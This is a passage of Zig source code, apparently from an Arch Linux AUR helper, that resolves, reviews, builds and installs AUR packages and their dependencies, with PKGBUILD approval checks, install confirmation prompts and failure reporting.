        try self.alpm.sync(false);
        try self.requirePkgbuildApproval(&prepared);
        try self.resolvePreparedDependencies(&prepared, &.{package_name});

        var selected = dependencyPlanningInfo(&prepared);
        selected.parsed_check_depends = null;
        if (!include_make_dependencies) selected.parsed_make_depends = null;

        var collection = DependencyCollection.init(self.allocator);
        defer collection.deinit();
        var visited = std.StringHashMap(void).init(self.allocator);
        defer {
            var keys = visited.keyIterator();
            while (keys.next()) |key| self.allocator.free(key.*);
            visited.deinit();
        }
        try visited.put(try self.allocator.dupe(u8, prepared.package_base), {});
        try self.collectDependencyInfoRecursive(&selected, &collection, &visited);
        try self.requireDependencyApprovals(&collection);
        if (collection.repo.items.len == 0 and collection.aur.items.len == 0) {
            self.raisePackageProgress(.aur_package_completed, package_name, 1, 1, "All dependencies are already installed");
            return;
        }
        self.raisePackageProgress(.aur_install_start, package_name, 1, 1, "Installing dependencies");
        try self.installCollection(&collection);
        self.raisePackageProgress(.aur_package_completed, package_name, 1, 1, "Dependencies installed successfully");
    }

    /// Builds and installs the named packages as build dependencies of a
    /// direct PKGBUILD build. A package whose name appears in the optional
    /// local PKGBUILD directory is staged from that directory instead of
    /// being downloaded from the AUR, so a direct build's own PKGBUILD can
    /// satisfy its dependency edge. Recursive dependencies are resolved and
    /// reviewed before anything is installed, and every package is installed
    /// with the dependency install reason.
    pub fn installAurBuildDependencies(
        self: *Self,
        dependency_names: []const []const u8,
        local_pkgbuild_directory: ?[]const u8,
    ) !void {
        var operation_scope = OperationScope.init(self, .install, if (dependency_names.len == 0) null else dependency_names[0]);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        try self.alpm.sync(false);

        var collection = DependencyCollection.init(self.allocator);
        defer collection.deinit();
        var visited = std.StringHashMap(void).init(self.allocator);
        defer {
            var keys = visited.keyIterator();
            while (keys.next()) |key| self.allocator.free(key.*);
            visited.deinit();
        }

        var prepared_count: usize = 0;
        for (dependency_names) |dependency_name| {
            var prepared = if (try self.prepareLocalPackageForBuild(dependency_name, local_pkgbuild_directory)) |local|
                local
            else
                try self.prepareRequiredPackageForBuild(dependency_name, null);
            var prepared_live = true;
            defer if (prepared_live) prepared.deinit(self.allocator);
            if (visited.contains(prepared.package_base)) continue;
            try visited.put(try self.allocator.dupe(u8, prepared.package_base), {});
            try self.requirePkgbuildApproval(&prepared);
            try self.resolvePreparedDependencies(&prepared, &.{dependency_name});
            var dependency_info = dependencyPlanningInfo(&prepared);
            try self.collectDependencyInfoRecursive(&dependency_info, &collection, &visited);
            try collection.addAur(&prepared, .build);
            prepared_live = false;
            prepared_count += 1;
        }

        if (prepared_count == 0) return;
        try self.requireDependencyApprovals(&collection);
        self.raisePackageProgress(.aur_install_start, dependency_names[0], 1, 1, "Installing AUR build dependencies");
        try self.installCollection(&collection);
        self.raisePackageProgress(.aur_install_done, dependency_names[0], 1, 1, "");
    }

    /// Prepares a dependency build from a PKGBUILD directory on disk instead
    /// of an AUR checkout. Returns null when the directory is absent or its
    /// PKGBUILD does not name the requested package, so callers fall back to
    /// the AUR.
    fn prepareLocalPackageForBuild(
        self: *Self,
        package_name: []const u8,
        directory: ?[]const u8,
    ) !?PreparedPackage {
        const base_directory = directory orelse return null;
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ base_directory, "PKGBUILD" });
        defer self.allocator.free(pkgbuild_path);
        const content = std.Io.Dir.cwd().readFileAlloc(
            self.io(),
            pkgbuild_path,
            self.allocator,
            .limited(max_file_size),
        ) catch |err| switch (err) {
            error.FileNotFound => return null,
            else => return err,
        };
        errdefer self.allocator.free(content);

        var names = (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .io = self.io(),
            .package_carch = self.shellybuild_config.build.carch,
        }).package_names_content(content) catch return null;
        defer names.deinit(self.allocator);

        var contains_name = false;
        for (names.items) |name| {
            if (std.mem.eql(u8, name, package_name)) {
                contains_name = true;
                break;
            }
        }
        if (!contains_name) return null;

        var info = try (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .io = self.io(),
            .selected_package_name = package_name,
            .package_carch = self.shellybuild_config.build.carch,
        }).parser_content(content, base_directory);
        errdefer info.deinit(self.allocator);
        try requireReviewInputs(self.allocator, self.io(), base_directory, &info);

        const owned_name = try self.allocator.dupe(u8, package_name);
        errdefer self.allocator.free(owned_name);
        const package_base = try self.allocator.dupe(
            u8,
            info.variables.get("pkgbase") orelse info.pkg_name orelse package_name,
        );
        errdefer self.allocator.free(package_base);
        const cache_path = try self.allocator.dupe(u8, base_directory);
        errdefer self.allocator.free(cache_path);
        const owned_pkgbuild_path = try self.allocator.dupe(u8, pkgbuild_path);
        errdefer self.allocator.free(owned_pkgbuild_path);

        var validation_results = try validatePkgbuildInfo(self.allocator, self.io(), &info, base_directory, content);
        errdefer validation_results.deinit(self.allocator);
        const digest = try reviewDigest(self.allocator, self.io(), base_directory, content, &info);

        const previous_commit = try self.allocator.alloc(u8, 0);
        errdefer self.allocator.free(previous_commit);
        const target_commit = try self.allocator.alloc(u8, 0);
        errdefer self.allocator.free(target_commit);
        const old_pkgbuild = try self.allocator.alloc(u8, 0);
        errdefer self.allocator.free(old_pkgbuild);

        return .{
            .package_name = owned_name,
            .package_base = package_base,
            .cache_path = cache_path,
            .pkgbuild_path = owned_pkgbuild_path,
            .previous_commit = previous_commit,
            .target_commit = target_commit,
            .old_pkgbuild = old_pkgbuild,
            .new_pkgbuild = content,
            .digest = digest,
            .info = info,
            .validation_results = validation_results,
        };
    }

    pub fn installPackages(self: *Self, package_names: []const []const u8) !void {
        var operation_scope = OperationScope.init(self, .install, if (package_names.len == 1) package_names[0] else null);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();

        var result = try self.installPackagesImpl(package_names);
        defer result.deinit(self.allocator);

        if (result.failures.len > 0) {
            self.reportPackageFailures(result.failures);
            return error.BuildFailed;
        }
    }

    const PackageFailure = struct {
        package_name: []const u8,
        reason: []const u8,
        owned_reason: ?[]u8 = null,
        diagnostic: ?review_integrity.Diagnostic = null,
        cause: ?anyerror = null,

        fn deinit(self: PackageFailure, allocator: std.mem.Allocator) void {
            allocator.free(self.package_name);
            if (self.owned_reason) |reason| allocator.free(reason);
            if (self.diagnostic) |value| {
                var diagnostic = value;
                diagnostic.deinit();
            }
        }
    };

    const PackageResult = struct {
        failures: []const PackageFailure,

        fn deinit(self: *PackageResult, allocator: std.mem.Allocator) void {
            for (self.failures) |failure|
                failure.deinit(allocator);
            allocator.free(self.failures);
        }
    };

    fn reportPackageFailures(self: *Self, failures: []const PackageFailure) void {
        for (failures, 0..) |failure, index| {
            self.raisePackageProgress(.aur_package_failed, failure.package_name, index + 1, failures.len, failure.reason);
            if (failure.cause) |cause| if (self.dispatcher.operation) |parent| {
                var operation = parent.child(.{ .backend = .aur, .kind = parent.envelope.kind, .subject = failure.package_name });
                operation.reportError(cause, failure.reason, "aur", null, false);
                operation.finish(.failed);
                self.package_error_generation +%= 1;
            };
        }
    }

    fn appendPackageFailure(
        self: *Self,
        failures: *std.ArrayList(PackageFailure),
        package_name: []const u8,
        reason: []const u8,
    ) !void {
        const owned_name = try self.allocator.dupe(u8, package_name);
        failures.append(self.allocator, .{
            .package_name = owned_name,
            .reason = reason,
        }) catch |err| {
            self.allocator.free(owned_name);
            return err;
        };
    }

    fn recordPreparationFailure(
        self: *Self,
        failures: *std.ArrayList(PackageFailure),
        package_name: []const u8,
        err: anyerror,
    ) !void {
        if (isAvailabilityError(err)) {
            const message = try self.availabilityFailureMessage(package_name, err);
            errdefer self.allocator.free(message);
            try self.appendPackageFailure(failures, package_name, message);
            failures.items[failures.items.len - 1].owned_reason = message;
            self.reportAvailabilityFailureMessage(err, message);
            return;
        }
        switch (err) {
            error.OutOfMemory,
            error.Cancelled,
            error.AccessDenied,
            error.ReadOnlyFileSystem,
            error.NoSpaceLeft,
            error.DiskQuota,
            error.ProcessFdQuotaExceeded,
            error.SystemFdQuotaExceeded,
            error.SystemResources,
            => return err,
            else => try self.appendPackageFailure(
                failures,
                package_name,
                if (self.preparation_diagnostic) |diagnostic| diagnostic.message else preparationFailureReason(err),
            ),
        }
        if (self.preparation_diagnostic) |diagnostic| {
            failures.items[failures.items.len - 1].diagnostic = diagnostic;
            self.preparation_diagnostic = null;
        }
        failures.items[failures.items.len - 1].cause = err;
    }

    fn installPackagesImpl(self: *Self, package_names: []const []const u8) !PackageResult {
        try self.checkCancelled();

        var failures: std.ArrayList(PackageFailure) = .empty;
        errdefer {
            for (failures.items) |failure| failure.deinit(self.allocator);
            failures.deinit(self.allocator);
        }

        var plans = try self.prepareInstallPlans(package_names, &failures);
        defer {
            for (plans.items) |*plan| plan.deinit(self.allocator);
            plans.deinit(self.allocator);
        }
        // Approve every requested PKGBUILD before sourcing any of them. Their
        // evaluated dependency trees are then fully reviewed before package
        // installation or build execution begins.
        try self.reviewInstallPlans(&plans, &failures);
        if (plans.items.len > 0) try self.confirmInstallPlans(plans.items);

        for (plans.items, 0..) |*plan, index| {
            try self.checkCancelled();
            const prepared = &plan.prepared;
            const package_name = prepared.package_name;
            const current = index + 1;

            const selected_optional = plan.selected_optional orelse &.{};
            const backend = self.dependencyBackend();
            var dependency_info = dependencyPlanningInfo(prepared);
            const build_only = try dependency_resolver.collectBuildOnlyDependencies(self.allocator, &dependency_info, self.no_check, backend);
            defer builder.deinitPaths(self.allocator, build_only);
            // Build-only dependencies are also removed when the operation
            // fails: the errdefer covers hard errors propagating out of
            // this iteration, while the soft-failure `continue` paths call
            // the cleanup explicitly before skipping to the next package.
            errdefer self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);

            self.requirePkgbuildApproval(prepared) catch |err| {
                try self.skipDeclinedPlan(plan, err);
                self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
                continue;
            };
            self.installCollection(&plan.dependencies) catch |err| {
                try self.skipDeclinedPlan(plan, err);
                self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
                continue;
            };

            try self.prepareBuildDirectory(prepared.cache_path);
            self.raisePackageProgress(.aur_build_start, package_name, current, plans.items.len, "Building package");
            const requested_names: []const []const u8 = @ptrCast(plan.requested_names.items);
            const artifacts = self.buildPreparedPackage(prepared, requested_names, false) catch |err| {
                try self.checkCancelled();
                if (err == error.Cancelled or err == error.OutOfMemory) return err;
                if (err == error.PkgbuildReviewDeclined and self.upgrade_reviews != null) {
                    try self.skipDeclinedPlan(plan, err);
                    self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
                    continue;
                }
                const owned_name = try self.allocator.dupe(u8, package_name);
                failures.append(self.allocator, .{
                    .package_name = owned_name,
                    .reason = buildFailureReason(err),
                    .cause = err,
                }) catch |append_err| {
                    self.allocator.free(owned_name);
                    return append_err;
                };
                self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
                continue;
            };
            defer package_builder.deinitArtifacts(self.allocator, artifacts);
            self.raisePackageProgress(.aur_build_done, package_name, current, plans.items.len, "");
            if (artifacts.len == 0) {
                const owned_name = try self.allocator.dupe(u8, package_name);
                failures.append(self.allocator, .{
                    .package_name = owned_name,
                    .reason = "The build for the requested package produced no matching package archive. Check the package() output and expected package names in the build details.",
                }) catch |err| {
                    self.allocator.free(owned_name);
                    return err;
                };
                self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
                continue;
            }
            self.raisePackageProgress(.aur_install_start, package_name, current, plans.items.len, "");
            const install_paths = try artifactPaths(self.allocator, artifacts);
            defer self.allocator.free(install_paths);
            try self.alpm.install_local_packages(install_paths, .{ .needed = self.needed });
            self.raisePackageProgress(.aur_install_done, package_name, current, plans.items.len, "");
            for (requested_names) |requested_name|
                self.updateVcsStoreForPackage(requested_name, prepared.pkgbuild_path) catch |err|
                    self.raiseBestEffortFailure(requested_name, vcs_metadata_update_warning, err);
            self.installSelectedOptionalDependencies(package_name, selected_optional) catch |err| {
                if (err == error.Cancelled or err == error.OutOfMemory) return err;
                try self.checkCancelled();
                self.raiseBestEffortFailure(package_name, "Some optional dependencies could not be installed. Review the transaction results to see which dependencies were installed.", err);
            };
            try self.checkCancelled();
            self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), current, plans.items.len);
            if (self.use_chroot or self.makepkg_command != null)
                self.cleanBuildArtifacts(prepared.cache_path);
            for (requested_names) |requested_name|
                self.raisePackageProgress(.aur_package_completed, requested_name, current, plans.items.len, "");
        }
        return .{ .failures = try failures.toOwnedSlice(self.allocator) };
    }

    fn reviewInstallPlans(self: *Self, plans: *std.ArrayList(PreparedInstall), failures: *std.ArrayList(PackageFailure)) !void {
        var index: usize = 0;
        while (index < plans.items.len) {
            const plan = &plans.items[index];
            self.requirePkgbuildApproval(&plan.prepared) catch |err| {
                try self.skipDeclinedPlan(plan, err);
                var removed = plans.orderedRemove(index);
                removed.deinit(self.allocator);
                continue;
            };
            index += 1;
        }
        index = 0;
        while (index < plans.items.len) {
            const plan = &plans.items[index];
            self.prepareReviewedPlan(plan) catch |err| {
                try self.checkCancelled();
                if (err == error.PkgbuildReviewDeclined) {
                    try self.skipDeclinedPlan(plan, err);
                } else {
                    for (plan.requested_names.items) |name|
                        try self.recordPreparationFailure(failures, name, err);
                }
                var removed = plans.orderedRemove(index);
                removed.deinit(self.allocator);
                continue;
            };
            if (plan.requested_names.items.len == 0) {
                var removed = plans.orderedRemove(index);
                removed.deinit(self.allocator);
                continue;
            }
            index += 1;
        }
    }

    fn prepareReviewedPlan(self: *Self, plan: *PreparedInstall) !void {
        try self.filterNeededTargets(plan);
        if (plan.requested_names.items.len > 0) try self.preparePlanDependencies(plan);
    }

    fn preparePlanDependencies(self: *Self, plan: *PreparedInstall) !void {
        try self.checkCancelled();
        var visited = std.StringHashMap(void).init(self.allocator);
        defer {
            var keys = visited.keyIterator();
            while (keys.next()) |key| self.allocator.free(key.*);
            visited.deinit();
        }
        const base = try self.allocator.dupe(u8, plan.prepared.package_base);
        visited.put(base, {}) catch |err| {
            self.allocator.free(base);
            return err;
        };
        try self.resolvePreparedDependencies(&plan.prepared, plan.requested_names.items);
        var dependency_info = dependencyPlanningInfo(&plan.prepared);
        try self.collectDependencyInfoRecursive(&dependency_info, &plan.dependencies, &visited);
        try self.requireDependencyApprovals(&plan.dependencies);
        if (self.use_isolated and plan.dependencies.aur.items.len != 0)
            return error.IsolatedAurDependencyUnsupported;
        plan.selected_optional = try self.selectOptionalDependencyValues(
            plan.prepared.package_name,
            dependencyOptionalValues(&plan.prepared),
        );
        try self.checkCancelled();
    }

    fn filterNeededTargets(self: *Self, plan: *PreparedInstall) !void {
        if (!self.needed or !canSkipNeededBuild(&plan.prepared)) return;
        const generated = try self.generateReviewedDependencySrcinfo(&plan.prepared);
        defer self.allocator.free(generated);
        var index: usize = 0;
        while (index < plan.requested_names.items.len) {
            const name = plan.requested_names.items[index];
            if (!isVcsPackage(name) and try self.skipCurrentTarget(name, generated)) {
                self.allocator.free(plan.requested_names.orderedRemove(index));
            } else index += 1;
        }
        // Reuse the evaluated metadata, selecting only members still requested.
        if (plan.requested_names.items.len > 0) {
            plan.prepared.dependency_metadata = try srcinfo.parseDependencyMetadata(
                self.allocator,
                self.io(),
                generated,
                plan.requested_names.items,
                self.shellybuild_config.build.carch,
            );
        }
    }

    fn skipCurrentTarget(self: *Self, name: []const u8, generated: []const u8) !bool {
        try self.checkCancelled();
        const candidate = try srcinfo.packageVersion(self.allocator, generated, name) orelse return false;
        defer self.allocator.free(candidate);
        const terminated_name = try self.allocator.dupeSentinel(u8, name, 0);
        defer self.allocator.free(terminated_name);
        var installed = try self.alpm.get_single_installed_package(terminated_name) orelse return false;
        defer installed.deinit(self.allocator);
        const installed_version = installed.version() orelse return false;
        if (AlpmManager.compare_package_versions(installed_version, candidate) != 0) return false;
        const message = try std.fmt.allocPrint(self.allocator, "Skipped {s}: {s} is already installed (--needed).", .{ name, candidate });
        defer self.allocator.free(message);
        self.raiseInfo(.informational_output, name, message, null, null);
        return true;
    }

    fn skipDeclinedPlan(self: *Self, plan: *const PreparedInstall, err: anyerror) !void {
        try self.checkCancelled();
        if (err != error.PkgbuildReviewDeclined) return err;
        const reviews = self.upgrade_reviews orelse return err;
        const reason = if (reviews.declined.contains(plan.prepared.package_base))
            "review declined"
        else
            "Installation cancelled because review of a required AUR dependency was declined.";
        for (plan.requested_names.items) |name| {
            if (containsConst(reviews.skipped.items, name)) continue;
            const owned_name = try self.allocator.dupe(u8, name);
            reviews.skipped.append(self.allocator, owned_name) catch |put_err| {
                self.allocator.free(owned_name);
                return put_err;
            };
            const message = try std.fmt.allocPrint(self.allocator, "Skipped {s}: {s}", .{ name, reason });
            defer self.allocator.free(message);
            self.raiseInfo(.informational_output, name, message, null, null);
        }
    }

    fn reportUpgradeSkips(self: *Self, reviews: *const UpgradeReviews) void {
        if (reviews.skipped.items.len == 0) return;
        const names = std.mem.join(self.allocator, ", ", reviews.skipped.items) catch return;
        defer self.allocator.free(names);
        const message = std.fmt.allocPrint(self.allocator, "Skipped {d} AUR package(s): {s}", .{ reviews.skipped.items.len, names }) catch return;
        defer self.allocator.free(message);
        self.raiseInfo(.informational_output, null, message, null, null);
    }

    fn isDeclinedPackage(self: *Self, name: []const u8) bool {
        const reviews = self.upgrade_reviews orelse return false;
        return reviews.declined.contains(self.pkgbase_cache.get(name) orelse name);
    }

    fn prepareInstallPlans(
        self: *Self,
        package_names: []const []const u8,
        failures: *std.ArrayList(PackageFailure),
    ) !std.ArrayList(PreparedInstall) {
        var plans: std.ArrayList(PreparedInstall) = .empty;
        errdefer {
            for (plans.items) |*plan| plan.deinit(self.allocator);
            plans.deinit(self.allocator);
        }
        for (package_names, 0..) |package_name, index| {
            const current = index + 1;
            self.raisePackageProgress(.aur_download_start, package_name, current, package_names.len, "");

            const package_base = self.resolvePkgbase(package_name) catch |err| {
                try self.recordPreparationFailure(failures, package_name, err);
                continue;
            };
            var existing_plan: ?*PreparedInstall = null;
            for (plans.items) |*candidate| {
                if (std.mem.eql(u8, candidate.prepared.package_base, package_base)) {
                    existing_plan = candidate;
                    break;
                }
            }
            if (existing_plan) |plan| {
                try plan.addRequestedName(self.allocator, package_name);
                self.raisePackageProgress(.aur_download_done, package_name, current, package_names.len, "");
                continue;
            }

            var plan = self.prepareInstall(package_name) catch |err| {
                try self.recordPreparationFailure(failures, package_name, err);
                continue;
            };
            errdefer plan.deinit(self.allocator);
            try plans.append(self.allocator, plan);
            self.raisePackageProgress(.aur_download_done, package_name, current, package_names.len, "");
        }
        return plans;
    }

    fn prepareInstall(self: *Self, package_name: []const u8) !PreparedInstall {
        var prepared = try self.preparePackageForBuild(package_name, null);
        errdefer prepared.deinit(self.allocator);

        var dependencies = DependencyCollection.init(self.allocator);
        errdefer dependencies.deinit();

        var requested_names: std.ArrayList([]u8) = .empty;
        errdefer {
            for (requested_names.items) |name| self.allocator.free(name);
            requested_names.deinit(self.allocator);
        }
        const requested_name = try self.allocator.dupe(u8, package_name);
        requested_names.append(self.allocator, requested_name) catch |err| {
            self.allocator.free(requested_name);
            return err;
        };

        return .{
            .prepared = prepared,
            .dependencies = dependencies,
            .requested_names = requested_names,
        };
    }

    fn requireDependencyApprovals(self: *Self, dependencies: *const DependencyCollection) !void {
        for (dependencies.aur.items) |*dependency| try self.requirePkgbuildApproval(&dependency.prepared);
    }

    fn confirmInstallPlans(self: *Self, plans: []const PreparedInstall) !void {
        const operation = self.dispatcher.operation orelse return;
        var arena = std.heap.ArenaAllocator.init(self.allocator);
        defer arena.deinit();
        const allocator = arena.allocator();
        var packages: std.ArrayList(operation_api.TransactionPackage) = .empty;
        defer packages.deinit(allocator);

        for (plans) |*plan| {
            const prepared = &plan.prepared;
            for (plan.requested_names.items) |requested_name|
                try appendTransactionPackage(&packages, allocator, .{
                    .name = requested_name,
                    .version = try prepared.info.get_full_version(allocator),
                    .repository = "AUR",
                    .package_base = prepared.package_base,
                    .revision = prepared.target_commit,
                    .source = .aur,
                    .role = .requested,
                });

            for (plan.dependencies.repo.items) |dependency| {
                if (self.use_isolated and dependency.role != .runtime) continue;
                try appendTransactionPackage(&packages, allocator, .{
                    .name = dependency.name,
                    .repository = "Repository",
                    .source = .repository,
                    .role = transactionRole(dependency.role),
                });
            }
            for (plan.dependencies.aur.items) |*dependency| {
                try appendTransactionPackage(&packages, allocator, .{
                    .name = dependency.prepared.package_name,
                    .version = try dependency.prepared.info.get_full_version(allocator),
                    .repository = "AUR",
                    .package_base = dependency.prepared.package_base,
                    .revision = dependency.prepared.target_commit,
                    .source = .aur,
                    .role = transactionRole(dependency.role),
                });
            }

            for (plan.selected_optional orelse &.{}) |raw| {
                const parsed = dependency_resolver.parseOptionalDependency(raw);
                if (self.isDeclinedPackage(parsed.name)) continue;
                if (containsConst(self.ignore_packages, parsed.name)) continue;
                const name_z = try allocator.dupeSentinel(u8, parsed.name, 0);
                const repository_name = self.alpm.find_remote_satisfier_for_dependency(name_z) catch null;
                if (repository_name) |name| {
                    if (containsConst(self.ignore_packages, name)) continue;
                }
                try appendTransactionPackage(&packages, allocator, .{
                    .name = repository_name orelse parsed.name,
                    .repository = if (repository_name != null) "Repository" else "AUR",
                    .source = if (repository_name != null) .repository else .aur,
                    .role = .optional_dependency,
                });
            }
        }

        var answer = try operation.ask(.{
            .kind = .confirm_transaction,
            .prompt = "Proceed with AUR package installation?",
            .transaction_plan = .{
                .action = .install,
                .packages = packages.items,
            },
            .default_response = .accepted,
        });
        defer answer.deinit(self.allocator);
        if (answer.response == .accepted) return;

        operation.context.cancel();
        return error.Cancelled;
    }

    pub fn removePackages(
        self: *Self,
        package_names: []const []const u8,
        flags: TransFlag,
        remove_optional_dependencies: bool,
    ) !void {
        var operation_scope = OperationScope.init(self, .remove, if (package_names.len == 0) null else package_names[0]);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        try self.removeRepoPackages(package_names, flags, !remove_optional_dependencies, .required);
        for (package_names) |package_name| {
            self.vcs_store.remove(package_name);
            try self.markVcsRemove(package_name);
            const package_base = try self.resolveCachedPkgbase(package_name);
            defer self.allocator.free(package_base);
            const cache_path = try self.cachePath(package_base);
            defer self.allocator.free(cache_path);
            _ = self.removeCacheDirectory(cache_path) catch false;
        }
        try self.saveVcsStore();
    }

    pub fn installPackageVersion(self: *Self, package_name: []const u8, commit: []const u8) !void {
        var operation_scope = OperationScope.init(self, .install, package_name);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        self.raisePackageProgress(.aur_download_start, package_name, 1, 1, "");
        var prepared = try self.prepareRequiredPackageForBuild(package_name, commit);
        defer prepared.deinit(self.allocator);
        self.raisePackageProgress(.aur_download_done, package_name, 1, 1, "");
        if (!self.needed) try self.alpm.sync(false);
        try self.requirePkgbuildApproval(&prepared);
        if (self.needed and canSkipNeededBuild(&prepared)) {
            const generated = try self.generateReviewedDependencySrcinfo(&prepared);
            defer self.allocator.free(generated);
            if (try self.skipCurrentTarget(package_name, generated)) return;
        }
        if (self.needed) try self.alpm.sync(false);
        try self.resolvePreparedDependencies(&prepared, &.{package_name});
        var dependency_info = dependencyPlanningInfo(&prepared);
        const build_only = try dependency_resolver.collectBuildOnlyDependencies(self.allocator, &dependency_info, self.no_check, self.dependencyBackend());
        defer builder.deinitPaths(self.allocator, build_only);
        // Build-only dependencies are also removed when the build, artifact
        // selection, or installation below fails.
        errdefer self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), 1, 1);
        var collection = DependencyCollection.init(self.allocator);
        defer collection.deinit();
        var visited = std.StringHashMap(void).init(self.allocator);
        defer {
            var keys = visited.keyIterator();
            while (keys.next()) |key| self.allocator.free(key.*);
            visited.deinit();
        }
        try visited.put(try self.allocator.dupe(u8, prepared.package_base), {});
        try self.collectDependencyInfoRecursive(&dependency_info, &collection, &visited);
        try self.requireDependencyApprovals(&collection);
        try self.installCollection(&collection);
        self.raisePackageProgress(.aur_build_start, package_name, 1, 1, "Building package");
        const artifacts = self.buildPreparedPackage(&prepared, &.{package_name}, true) catch {
            self.raisePackageProgress(.aur_package_failed, package_name, 1, 1, "Could not build the requested package. See the build details for the failed stage and command output.");
            return error.BuildFailed;
        };
        defer package_builder.deinitArtifacts(self.allocator, artifacts);
        self.raisePackageProgress(.aur_build_done, package_name, 1, 1, "");
        if (artifacts.len == 0) {
            self.raisePackageProgress(.aur_package_failed, package_name, 1, 1, "The build for the requested package produced no matching package archive. Check the package() output and expected package names in the build details.");
            return error.NoBuiltPackages;
        }
        self.raisePackageProgress(.aur_install_start, package_name, 1, 1, "");
        const install_paths = try artifactPaths(self.allocator, artifacts);
        defer self.allocator.free(install_paths);
        try self.alpm.install_local_packages(install_paths, .{ .needed = self.needed });
        self.raisePackageProgress(.aur_install_done, package_name, 1, 1, "");
        self.updateVcsStoreForPackageCommit(package_name, prepared.target_commit) catch |err|
            self.raiseBestEffortFailure(package_name, vcs_metadata_update_warning, err);
        self.removeBuildOnlyDependencies(package_name, @ptrCast(build_only), 1, 1);
        self.raisePackageProgress(.aur_package_completed, package_name, 1, 1, "");
    }

    fn dependencyBackend(self: *Self) dependency_resolver.Backend {
        return .{
            .context = self,
            .is_installed = dependencyIsInstalled,
            .find_repo_satisfier = dependencyRepoSatisfier,
        };
    }

    fn dependencyIsInstalled(context: ?*anyopaque, dependency: [:0]const u8) anyerror!bool {
        const self: *Self = @ptrCast(@alignCast(context));
        return self.alpm.is_dependency_satisfied_by_installed_packages(dependency);
    }

    fn dependencyRepoSatisfier(context: ?*anyopaque, dependency: [:0]const u8) anyerror!?[]const u8 {
        const self: *Self = @ptrCast(@alignCast(context));
        return self.alpm.find_remote_satisfier_for_dependency(dependency) catch |err| switch (err) {
            error.PkgNotFound => return null,
            else => return err,
        };
    }

    fn collectDependencyInfoRecursive(
        self: *Self,
        info: *const PkgbuildInfo,
        collection: *DependencyCollection,
        visited: *std.StringHashMap(void),
    ) !void {
        var resolution = try dependency_resolver.resolve(self.allocator, info, self.no_check, self.dependencyBackend());
        defer resolution.deinit(self.allocator);
        for (resolution.repo_packages) |dependency| {
            if (containsConst(self.ignore_packages, dependency.name)) {
                return error.IgnoredDependency;
            }
            try collection.addRepo(dependency.name, dependency.role);
        }
        for (resolution.aur_packages) |dependency| {
            var preferred = try self.preferBinaryVariant(dependency.dependency);
            defer preferred.deinit(self.allocator);
            var prepared = self.preparePackageForBuild(preferred.name, null) catch |err| switch (err) {
                error.AurPackageNotFound => blk: {
                    const providers = self.aur_client.findProviders(preferred.name) catch |lookup_err| {
                        self.reportAvailabilityFailure(preferred.name, lookup_err);
                        return lookup_err;
                    };
                    defer rpc.deinitStrings(self.allocator, providers);
                    const chosen = try self.chooseProvider(preferred.name, providers) orelse {
                        self.reportAvailabilityFailure(preferred.name, err);
                        return err;
                    };
                    preferred.deinit(self.allocator);
                    preferred = try dependency_resolver.cloneDependency(self.allocator, dependency.dependency);
                    self.allocator.free(preferred.name);
                    preferred.name = try self.allocator.dupe(u8, chosen);
                    break :blk try self.prepareRequiredPackageForBuild(preferred.name, null);
                },
                else => {
                    self.reportAvailabilityFailure(preferred.name, err);
                    return err;
                },
            };
            var prepared_live = true;
            defer if (prepared_live) prepared.deinit(self.allocator);
            if (visited.contains(prepared.package_base)) continue;
            if (preferred.operator.len != 0) {
                const child_version = try prepared.info.get_full_version(self.allocator);
                defer self.allocator.free(child_version);
                if (!(try version.satisfies(self.allocator, child_version, preferred.operator, preferred.version))) continue;
            }
            if (containsConst(self.ignore_packages, prepared.package_name)) {
                return error.IgnoredDependency;
            }
            try visited.put(try self.allocator.dupe(u8, prepared.package_base), {});
            try self.requirePkgbuildApproval(&prepared);
            try self.resolvePreparedDependencies(&prepared, &.{preferred.name});
            var dependency_info = dependencyPlanningInfo(&prepared);
            try self.collectDependencyInfoRecursive(&dependency_info, collection, visited);
            try collection.addAur(&prepared, dependency.role);
            prepared_live = false;
        }
    }

    fn installCollection(self: *Self, collection: *const DependencyCollection) !void {
        // Recheck before installing even repository dependencies: a later review
        // may have declined an AUR base shared with an earlier plan.
        try self.requireDependencyApprovals(collection);
        if (self.use_isolated) {
            // Repository build inputs belong only in the guest. The final
            // archive transaction resolves runtime dependencies on the host.
            if (collection.aur.items.len != 0) return error.IsolatedAurDependencyUnsupported;
            return;
        }
        if (collection.repo.items.len > 0) {
            const names = try self.allocator.alloc([]const u8, collection.repo.items.len);
            defer self.allocator.free(names);
            for (collection.repo.items, names) |dependency, *name| name.* = dependency.name;
            try self.installRepoPackagesConst(names, .{ .alldeps = true });
        }
        for (collection.aur.items) |*dependency|
            try self.buildAndInstallDependency(&dependency.prepared);
    }

    fn buildAndInstallDependency(self: *Self, dependency: *PreparedPackage) !void {
        if (self.currently_installing_dependencies.contains(dependency.package_base)) return;
        const key = try self.allocator.dupe(u8, dependency.package_base);
        try self.currently_installing_dependencies.put(key, {});
        defer {
            _ = self.currently_installing_dependencies.remove(dependency.package_base);
            self.allocator.free(key);
        }
        const start_message = std.fmt.allocPrint(self.allocator, "Building AUR dependency {s}", .{dependency.package_name}) catch null;
        defer if (start_message) |message| self.allocator.free(message);
        self.raisePackageProgress(.aur_build_start, dependency.package_name, 1, 1, start_message orelse "Building AUR dependency");
        const artifacts = self.buildPreparedPackage(dependency, &.{dependency.package_name}, false) catch |err| {
            try self.checkCancelled();
            if (err == error.PkgbuildReviewDeclined and self.upgrade_reviews != null) return err;
